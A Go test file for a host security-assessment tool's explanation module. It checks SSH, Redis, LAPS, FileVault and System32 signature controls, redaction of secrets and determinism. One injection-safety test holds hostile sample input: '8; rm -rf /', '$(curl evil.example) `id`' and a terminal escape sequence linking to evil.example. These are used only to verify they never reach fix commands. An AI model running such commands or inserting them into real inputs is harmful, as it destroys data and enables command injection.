package explain_test

import (
	"encoding/json"
	"strings"
	"testing"
	"time"

	"github.com/jasonachkar/lasa/internal/assessment"
	"github.com/jasonachkar/lasa/internal/controlspec"
	"github.com/jasonachkar/lasa/internal/domain"
	"github.com/jasonachkar/lasa/internal/explain"
)

func v4Item(id string) (controlspec.V4Item, bool) {
	for _, item := range controlspec.LinuxV4 {
		if item.ID == id {
			return item, true
		}
	}
	return controlspec.V4Item{}, false
}

func observation(key, value, source string) domain.Observation {
	return domain.Observation{ID: "obs-" + key, Key: key, Value: value, State: domain.Observed, Subject: "fixture-host", Source: source, Collector: "fixture", At: fixtureTime}
}

func explainControl(t *testing.T, osName, id string, observations ...domain.Observation) (domain.ControlResult, explain.Detail, domain.Snapshot) {
	t.Helper()
	snap := domain.Snapshot{Host: domain.Host{ID: "fixture-host", OS: osName}, Completed: fixtureTime, Observations: observations}
	results, assessed, _ := assessment.Evaluate(&snap, assessment.Options{Selected: map[string]bool{id: true}})
	if len(results) != 1 {
		t.Fatalf("%s: %d results", id, len(results))
	}
	snap.ControlResults, snap.Assessment = results, &assessed
	detail, ok := explain.New(snap).Control(id)
	if !ok {
		t.Fatalf("%s: no explanation", id)
	}
	return results[0], detail, snap
}

func allText(d explain.Detail) string {
	b, _ := json.Marshal(d)
	return string(b)
}

const powerPlist = "/Library/Preferences/com.apple.PowerManagement.plist"

func keyDestruction(ac, battery string, extra ...domain.Observation) []domain.Observation {
	const key = "macos.storage.pmset.destroy_fv_key_on_standby"
	var out, profiles []domain.Observation
	worst := "true"
	for _, p := range []struct{ slug, name, value string }{{"ac_power", "AC Power", ac}, {"battery_power", "Battery Power", battery}} {
		o := observation(key+".profile."+p.slug, p.value, powerPlist)
		digit := "1"
		if p.value == "false" {
			digit, worst = "0", "false"
		}
		o.Limitations = []string{p.name + " DestroyFVKeyOnStandby=" + digit}
		profiles = append(profiles, o)
	}
	aggregate := observation(key, worst, powerPlist)
	for _, p := range profiles {
		aggregate.Evidence = append(aggregate.Evidence, p.ID)
	}
	out = append(out, aggregate)
	out = append(out, profiles...)
	return append(out, extra...)
}

func TestKeyDestructionNamesTheFailingProfile(t *testing.T) {
	const id = "LASA-MACOS-STOR-004"
	_, battery, _ := explainControl(t, "darwin", id, keyDestruction("true", "false")...)
	want := "The battery profile has key destruction set to 0. This baseline requires 1 on both active profiles. The AC profile already meets that requirement."
	if battery.Lead != want {
		t.Fatalf("lead = %q", battery.Lead)
	}
	_, ac, _ := explainControl(t, "darwin", id, keyDestruction("false", "true")...)
	if !strings.HasPrefix(ac.Lead, "The AC profile has key destruction set to 0.") {
		t.Fatalf("inverse lead = %q", ac.Lead)
	}
	for name, d := range map[string]explain.Detail{"battery": battery, "ac": ac} {
		flag, other := "-b", "-c"
		if name == "ac" {
			flag, other = "-c", "-b"
		}
		changes := strings.Join(d.Fix.Change, "\n")
		if !strings.Contains(changes, "pmset "+flag+" destroyfvkeyonstandby 1") || strings.Contains(changes, "pmset "+other) || strings.Contains(changes, "pmset -a") {
			t.Fatalf("%s: fix must change only the failing source: %q", name, changes)
		}
		for _, e := range d.Graph.Edges {
			if strings.Contains(e.Verb, "reach") && e.State != explain.EdgeUnknown {
				t.Fatalf("%s: key access was asserted: %+v", name, e)
			}
		}
	}
	_, both, _ := explainControl(t, "darwin", id, keyDestruction("true", "true")...)
	if len(both.Fix.Change) != 0 || !strings.Contains(both.Lead, "No change is needed") {
		t.Fatalf("compliant profiles: %q %v", both.Lead, both.Fix.Change)
	}

	_, silicon, _ := explainControl(t, "darwin", id, keyDestruction("true", "false", observation("macos.platform.arch", "arm64", "sysctl"))...)
	if !strings.Contains(allText(silicon), "Secure Enclave") || strings.Contains(allText(battery), "This is an Apple silicon") {
		t.Fatal("hardware caveat must follow the observed architecture")
	}
}

func TestEmptySSHPasswords(t *testing.T) {
	const id = "LASA-LNX-SSH-0327"
	item, ok := v4Item(id)
	if !ok {
		t.Fatal("control not registered")
	}
	bad := observation(item.Key, "yes", "/etc/ssh/sshd_config.d/10-local.conf")
	result, detail, _ := explainControl(t, "linux", id, bad, observation("ssh.installed", "true", "package"))
	if result.Status != domain.ControlFail {
		t.Fatalf("%s: %s %s (%s)", id, result.Status, result.Reason, item.Key)
	}
	text := allText(detail)
	for _, want := range []string{"10-local.conf", "sshd -T", "empty password", "not established"} {
		if !strings.Contains(text, want) {
			t.Errorf("missing %q", want)
		}
	}
	unresolved := bad
	unresolved.State, unresolved.Value, unresolved.ReasonCode = domain.Unknown, "", domain.ReasonConflictingEvidence
	result, detail, _ = explainControl(t, "linux", id, unresolved, observation("ssh.installed", "true", "package"))
	if result.Status != domain.ControlUnknown || !strings.Contains(detail.Fix.Change[0], "Do not change anything yet") {
		t.Fatalf("unresolved source: %s %v", result.Status, detail.Fix.Change)
	}
}

func TestRedisAuthenticationStaysPresenceOnly(t *testing.T) {
	const id = "LASA-LNX-CFG-0498"
	const setting = "lnx4.cfg.redis_conf.requirepass"
	absent := observation(setting, domain.PresenceAbsent, "/etc/redis/redis.conf")
	present := observation("workload.redis.present", "true", "/usr/bin/redis-server")
	result, detail, _ := explainControl(t, "linux", id, absent, present)
	if result.Status != domain.ControlFail {
		t.Fatalf("%s %s", result.Status, result.Reason)
	}
	if !strings.Contains(detail.Lead, "does not show that Redis accepts unauthenticated clients") {
		t.Fatalf("lead = %q", detail.Lead)
	}
	for _, e := range detail.Graph.Edges {
		if e.Verb != "records" && e.State == explain.EdgeObserved {
			t.Fatalf("unproven step drawn as observed: %+v", e)
		}
	}
	// A raw value from an old report is never shown.
	secret := observation(setting, "hunter2-fixture-secret", "/etc/redis/redis.conf")
	_, leaked, _ := explainControl(t, "linux", id, secret, present)
	if strings.Contains(allText(leaked), "hunter2") {
		t.Fatal("explanation exposed a credential value")
	}
	unreadable := absent
	unreadable.State, unreadable.Value, unreadable.ReasonCode = domain.Unknown, "", domain.ReasonPermissionDenied
	result, detail, _ = explainControl(t, "linux", id, unreadable, present)
	if result.Status != domain.ControlUnknown || len(detail.Risk.Unknowns) == 0 {
		t.Fatalf("unreadable: %s", result.Status)
	}
}

func TestLAPSPolicyLength(t *testing.T) {
	const id = "LASA-WIN-V4-POL-0571"
	key := "win4.pol.software_policies_microsoft_windows_laps_passwordlength"
	source := `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\LAPS\PasswordLength`
	short, shortDetail, _ := explainControl(t, "windows", id, observation(key, "8", source))
	long, longDetail, _ := explainControl(t, "windows", id, observation(key, "20", source))
	if short.Status != domain.ControlFail || long.Status != domain.ControlPass {
		t.Fatalf("short=%s long=%s", short.Status, long.Status)
	}
	if !strings.Contains(shortDetail.Lead, "8") || !strings.Contains(shortDetail.Lead, "14") || shortDetail.Lead == longDetail.Lead {
		t.Fatalf("leads: %q / %q", shortDetail.Lead, longDetail.Lead)
	}
	if !strings.Contains(allText(shortDetail), "CSP") || !strings.Contains(shortDetail.Fix.Owner, "Group Policy") {
		t.Fatal("policy precedence or owner missing")
	}
	blocked := observation(key, "", source)
	blocked.State, blocked.ReasonCode = domain.Unknown, domain.ReasonPermissionDenied
	result, detail, _ := explainControl(t, "windows", id, blocked)
	if result.Status != domain.ControlUnknown || detail.Lead == shortDetail.Lead {
		t.Fatalf("blocked: %s %q", result.Status, detail.Lead)
	}
}

func TestSystemSignatureInventory(t *testing.T) {
	const id, key = "LASA-WIN-INT-001", "win.int.unsigned_system32_binaries_count"
	item := func(name, value string) domain.Observation {
		o := observation(key+".item."+name, value, `C:\Windows\System32\`+name)
		if value == "" {
			o.State = domain.Unknown
		}
		return o
	}
	unknown := observation(key, "", "WinVerifyTrust/System32")
	unknown.State, unknown.ReasonCode = domain.Unknown, domain.ReasonPartialEvidence
	result, detail, _ := explainControl(t, "windows", id, unknown, item("cmd.exe", "signed"), item("lsass.exe", ""))
	if result.Status != domain.ControlUnknown || !strings.Contains(detail.Lead, "lsass.exe") || !strings.Contains(detail.Lead, "not a pass") {
		t.Fatalf("incomplete inventory: %s %q", result.Status, detail.Lead)
	}
	failed := observation(key, "1", "WinVerifyTrust/System32")
	failed.Completeness = "partial"
	result, detail, _ = explainControl(t, "windows", id, failed, item("cmd.exe", "unsigned"), item("lsass.exe", ""), item("svchost.exe", "signed"))
	if result.Status != domain.ControlFail {
		t.Fatalf("a verified failure was lost to incomplete coverage: %s %s", result.Status, result.Reason)
	}
	if !strings.Contains(detail.Lead, "failed for cmd.exe") || !strings.Contains(detail.Lead, "Not checked: lsass.exe") {
		t.Fatalf("lead = %q", detail.Lead)
	}
	if detail.Resources.Fail != 1 || detail.Resources.Unknown != 1 || detail.Resources.Pass != 1 {
		t.Fatalf("resources = %+v", detail.Resources)
	}
}

// Text from a report is data. It must not reach a command, and terminal
// control sequences must not survive rendering (see the report package).
func TestReportTextNeverBecomesACommand(t *testing.T) {
	const id, key = "LASA-WIN-V4-POL-0571", "win4.pol.software_policies_microsoft_windows_laps_passwordlength"
	hostile := observation(key, "8; rm -rf /", "$(curl evil.example) `id`")
	hostile.Limitations = []string{"\x1b]8;;http://evil.example\x07click"}
	_, detail, _ := explainControl(t, "windows", id, hostile)
	commands := strings.Join(detail.Fix.Check, "\n")
	for _, bad := range []string{"evil", "rm -rf", "`id`"} {
		if strings.Contains(commands, bad) {
			t.Fatalf("report text reached a command: %q", commands)
		}
	}
}

func TestExplanationIsDeterministic(t *testing.T) {
	observations := keyDestruction("true", "false")
	_, first, snap := explainControl(t, "darwin", "LASA-MACOS-STOR-004", observations...)
	start := time.Now()
	for range 50 {
		again, _ := explain.New(snap).Control("LASA-MACOS-STOR-004")
		if allText(again) != allText(first) {
			t.Fatal("explanation changed between runs")
		}
	}
	t.Logf("50 cold explanations in %s", time.Since(start))
}

// Keys and markers below are the ones the collectors emit.
func TestAbsentSoftwareIsExplainedByWhatWasInspected(t *testing.T) {
	redis := observation("lnx4.cfg.redis_conf.requirepass", "", "/etc/redis/redis.conf")
	redis.State = domain.NotApplicable
	present := observation("workload.redis.present", "true", "/usr/bin/redis-server")
	result, absent, _ := explainControl(t, "linux", "LASA-LNX-CFG-0498", redis, present)
	if result.Status != domain.ControlNotApplicable || !strings.Contains(absent.Lead, "no program that reads /etc/redis/redis.conf") || len(absent.Fix.Change) != 0 {
		t.Fatalf("absent software: %s %q %v", result.Status, absent.Lead, absent.Fix.Change)
	}
	office := observation("win4.off.software_policies_microsoft_office_16_0_word_security_vbawarnings", "office_application_absent", `HKLM\SOFTWARE\Policies\Microsoft\office\16.0\word\security`)
	office.State = domain.NotApplicable
	result, word, _ := explainControl(t, "windows", "LASA-WIN-V4-OFF-0456", office)
	if result.Status != domain.ControlNotApplicable || !strings.Contains(word.Lead, "not installed") || !strings.Contains(word.Lead, "per-user") {
		t.Fatalf("absent Office: %s %q", result.Status, word.Lead)
	}
	if strings.Contains(allText(word), "no presence condition") || len(word.Fix.Change) != 0 {
		t.Fatalf("contradictory or unnecessary guidance: %s", allText(word))
	}
	// The same control with the application present and the policy unread is not excluded.
	blocked := office
	blocked.State, blocked.Value, blocked.ReasonCode = domain.Unknown, "", domain.ReasonPermissionDenied
	result, open, _ := explainControl(t, "windows", "LASA-WIN-V4-OFF-0456", blocked)
	if result.Status != domain.ControlUnknown || strings.Contains(open.Lead, "not installed") {
		t.Fatalf("unreadable policy: %s %q", result.Status, open.Lead)
	}
}

func TestShadowedSSHValueIsNotReported(t *testing.T) {
	item, ok := v4Item("LASA-LNX-SSH-0327")
	if !ok {
		t.Fatal("control not registered")
	}
	// The collector records only the winning value and the file it came from.
	winner := observation(item.Key, "no", "/etc/ssh/sshd_config.d/10-local.conf")
	result, detail, _ := explainControl(t, "linux", "LASA-LNX-SSH-0327", winner, observation("ssh.installed", "true", "package"))
	if result.Status != domain.ControlPass || !strings.Contains(detail.Lead, "10-local.conf") || len(detail.Fix.Change) != 0 {
		t.Fatalf("winning drop-in: %s %q %v", result.Status, detail.Lead, detail.Fix.Change)
	}
}

func TestKeyDestructionManagedUnreadableAndVirtual(t *testing.T) {
	const id = "LASA-MACOS-STOR-004"
	managed := keyDestruction("true", "false")
	for i := range managed {
		if strings.HasSuffix(managed[i].Key, "battery_power") {
			managed[i].Source = "/Library/Managed Preferences/com.apple.PowerManagement.plist"
		}
	}
	_, detail, _ := explainControl(t, "darwin", id, managed...)
	if !strings.Contains(detail.Fix.Owner, "management profile") || strings.Contains(strings.Join(detail.Fix.Change, " "), "sudo pmset") {
		t.Fatalf("managed value: %q %v", detail.Fix.Owner, detail.Fix.Change)
	}
	unreadable := observation("macos.storage.pmset.destroy_fv_key_on_standby", "", powerPlist)
	unreadable.State, unreadable.ReasonCode = domain.Unknown, domain.ReasonPermissionDenied
	result, detail, _ := explainControl(t, "darwin", id, unreadable)
	if result.Status != domain.ControlUnknown || strings.Contains(strings.Join(detail.Fix.Change, " "), "sudo pmset") {
		t.Fatalf("unreadable: %s %v", result.Status, detail.Fix.Change)
	}
	virtual := append(keyDestruction("false", "false"), observation("platform.environment", "vm", "sysctl"))
	result, detail, _ = explainControl(t, "darwin", id, virtual...)
	if result.Status != domain.ControlNotApplicable || !strings.Contains(detail.Lead, "virtual machine") || len(detail.Fix.Change) != 0 || len(detail.Graph.Edges) != 0 {
		t.Fatalf("virtual machine: %s %q", result.Status, detail.Lead)
	}
}
